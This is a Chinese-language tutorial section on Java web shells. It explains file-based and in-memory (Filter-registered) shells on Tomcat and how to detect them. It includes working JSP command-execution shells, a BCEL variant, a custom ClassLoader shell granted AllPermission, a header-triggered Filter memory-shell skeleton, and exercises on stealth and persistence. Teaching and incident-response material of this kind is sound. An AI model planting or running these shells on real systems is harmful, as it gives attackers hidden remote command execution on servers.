WebShell
========================================

本节导学
----------------------------------------
学完这一节，你能说清 Java 侧的 Shell 为什么可以"不落文件"，能认出 BCEL、自定义类加载器、TemplatesImpl 这几类写法的共同结构，也能从流量与 JVM 状态里判断一台机器上有没有内存马。
前置知识：类加载与 ``defineClass``\ （见 ``language/java/class``）、反射与 ``invoke``\ （见 ``language/java/basic``）、Servlet 与容器（见 ``language/java/framework``）。
工作中它出现在：权限维持、应急响应时判断"删了文件为什么还在"、以及审计上传功能时评估真正的风险。

原理
----------------------------------------
WebShell 的本质只有一句话：让容器在收到某个请求时，执行你给的字节码或命令。类比在别人家里装一个"遥控开关"：文件马是把开关装在墙上（有实体，能被找到），内存马是把开关接到电闸的逻辑里（没有文件，重启才消失）。

因果链：Java 的类可以在运行时被定义与注册 → 容器的 Servlet/Filter/Listener 都在注册表里 → 只要能拿到注册表或类加载器，就能在内存里加一个入口 → 请求进来时容器按注册表分发，于是你的代码被调用。

分类与判断
----------------------------------------
按落点分，判据是磁盘上有没有东西。
- 文件马：``.jsp`` / ``.jspx`` / ``.war`` 落在 webapps 里，能按路径访问
- 内存马：不落盘，靠动态注册 Servlet、Filter、Listener 或 Valve 生效，重启即消失
- 半内存马：落一个极小的加载器，真正的逻辑从远程或属性里取

按加载方式分，判据是拿字节码的手段。
- 自定义 ``ClassLoader``：``defineClass`` 直接定义字节数组
- BCEL：用 ``com.sun.org.apache.bcel.internal.util.ClassLoader`` 解析 ``$$BCEL$$`` 串
- ``URLClassLoader``：从远程 jar 或目录加载
- ``TemplatesImpl``：借 ``defineClass`` 在反序列化链里定义类，常出现在 gadget 中
- ``ScriptEngine`` / ``Nashorn``：直接求值脚本，不需要 defineClass

按触发方式分，判据是请求特征。
- 参数触发：``?cmd=`` 一类明显参数
- 请求头触发：把命令放在 ``User-Agent``、``X-Forwarded-For`` 里，隐蔽性更好
- 路径触发：特定 URI 才进你的 Filter，扫描器很难命中

前置知识速查
----------------------------------------
- JSP 里能直接用 ``request``、``response``、``session`` 等隐式对象
- ``Runtime.getRuntime().exec(cmd)`` 返回 ``Process``，要读 ``getInputStream()`` 才有回显
- ``defineClass(name, bytes, off, len, protectionDomain)`` 是受保护方法，需继承 ``ClassLoader``
- ``ProtectionDomain`` + ``Permissions`` + ``AllPermission`` 可以让新类拿到全部权限
- Filter 注册在 ``FilterDef`` / ``FilterMap`` 里，Servlet 注册在 ``Wrapper`` 里，Listener 在 ``ApplicationContext`` 里

环境准备
----------------------------------------
- 一个本地 Tomcat 9，``webapps/ROOT`` 下放实验用 JSP，端口用 PORT 占位
- 一个 JSP 上传点或文件写入点，模拟真实入口
- Arthas 或 ``jcmd`` + ``jmap``，用来看 JVM 里多出来的类
- 抓包工具，用来对比正常请求与马请求的差异

最小文件马
----------------------------------------
::

    <%@ page import="java.util.*,java.io.*" %>
    <%
      String cmd = request.getParameter("cmd");
      Process p = Runtime.getRuntime().exec(new String[]{"/bin/sh","-c",cmd});
      BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
      String line; while ((line = br.readLine()) != null) { out.println(line); }
    %>

应看到：访问 ``/shell.jsp?cmd=id`` 返回当前用户信息。若返回空，是没读 ``getInputStream()``，或容器禁用了 ``exec``。

BCEL 字节码变式
----------------------------------------
::

    String bcelCode = "$$BCEL$$...";
    response.getOutputStream().write(
        String.valueOf(new ClassLoader().loadClass(bcelCode)
            .getConstructor(String.class).newInstance(request.getParameter("cmd")))
        .getBytes());

应看到：请求后返回命令结果。判据是"类名以 ``$$BCEL$$`` 开头且被 loadClass 当成类名解析"——8u251 起该 ClassLoader 被删除，这条路随之失效。

自定义类加载器
----------------------------------------
::

    new ClassLoader() {
        @Override
        public Class<?> loadClass(String name) throws ClassNotFoundException {
            if (name.contains("shell")) { return findClass(name); }
            return super.loadClass(name);
        }
        @Override
        protected Class<?> findClass(String name) throws ClassNotFoundException {
            byte[] bytes = Base64.getDecoder().decode("...");
            PermissionCollection pc = new Permissions();
            pc.add(new AllPermission());
            ProtectionDomain pd = new ProtectionDomain(
                new CodeSource(null, (Certificate[]) null), pc, this, null);
            return this.defineClass(name, bytes, 0, bytes.length, pd);
        }
    }.loadClass("shell").getConstructor(String.class)
     .newInstance(request.getParameter("cmd")).toString().getBytes();

应看到：类被定义并实例化，构造或方法里执行命令。注意 ``loadClass`` 里用 ``contains`` 判断，是为了跳过双亲委派直接 ``findClass``。

执行与反射变式
----------------------------------------
- 执行命令：``java.lang.ProcessBuilder#start``、``java.lang.Runtime#exec``、``TemplatesImpl``
- 反射调用：``Class.forName``、``Method.invoke``、``MethodAccessor.invoke``
- 其他入口：``java.beans.Expression``、``java.lang.ClassLoader``、``java.net.URLClassLoader``、``jdk.nashorn.internal.runtime.ScriptLoader``、``ObjectInputStream.resolveClass``、``ScriptEngine#eval``、``ScriptEngineManager``、``ToolProvider.getSystemJavaCompiler``
- 容器对象：Servlet、Filter、Listener 三类注册点，都是内存马的落点

内存马的最小骨架
----------------------------------------
::

    // 1) 写一个 Filter，按请求头判断是否执行
    public class ShellFilter implements Filter {
        public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) {
            String cmd = ((HttpServletRequest) req).getHeader("X-Cmd");
            if (cmd != null) { try { Runtime.getRuntime().exec(cmd); } catch (Exception e) {} }
            chain.doFilter(req, res);
        }
    }

    // 2) 反射拿到 StandardContext，注册 FilterDef 与 FilterMap
    //    关键三步：addFilterDef → addFilterMap → filterStart
    Object ctx = ...; // 从 request.getServletContext() 反射取 ApplicationContext
    // 3) 之后所有请求都会经过你的 Filter

应看到：注册成功后 ``GET /`` 带上 ``X-Cmd: id`` 即可执行，而磁盘上没有任何新文件。用 ``jcmd PID GC.class_histogram`` 能看到多出来的类。

验证与判读
----------------------------------------
- 文件马：路径可访问且回显命令结果，最直接
- 内存马：文件系统干净但行为异常，靠类直方图与 Filter 链对比确认
- 只有报错：多为权限或类名冲突，先看容器日志
- 失败时先查三件事：类能否被定义、注册表是否拿到、请求是否经过你注册的那条链

常见坑
----------------------------------------
- 现象：JSP 里 ``exec`` 无输出。原因：没读进程的输出流，或命令需要 shell 解释。
- 现象：BCEL 串加载失败。原因：JDK 已是 8u251 之后，该类被移除。
- 现象：内存马注册后不生效。原因：注册到了错误的 Context，或容器未调用 ``filterStart``。
- 现象：重启后马消失。原因：内存马的固有属性，需要持久化就得有落点。
- 现象：定义了类却报 ``SecurityException``。原因：``ProtectionDomain`` 权限不足或类名重复。

练习
----------------------------------------
1. 写一个最小 JSP 文件马，只接受 ``?cmd=`` 并有回显
2. 把命令改成从请求头读取，说明这样做的隐蔽性收益
3. 用自定义 ``ClassLoader`` 加载一段字节码，打印一个字符串
4. 在本地 Tomcat 注册一个 Filter 型内存马，用类直方图证明它存在
5. 组合题：目标禁止写 webapps 目录，设计一条只依赖已有上传点与类加载的方案

小结
----------------------------------------
原理：容器按注册表分发请求，能定义类或改注册表就能加一个入口。
判据：磁盘有无文件、类直方图有无新增、请求头是否被当作命令源。
动作：先用文件马验证执行能力，再考虑内存注册；排查时从类与注册表两个方向找。

参考链接
----------------------------------------
- `Apache Tomcat 文档：Filter 与 Servlet 配置 <https://tomcat.apache.org/tomcat-9.0-doc/config/filter.html>`_
- `Java SE 反射与类加载 <https://docs.oracle.com/en/java/javase/17/docs/api/java.base/java/lang/ClassLoader.html>`_
- `OWASP: Web Shell 检测与处置 <https://owasp.org/www-community/vulnerabilities/Malicious_File_Execution>`_
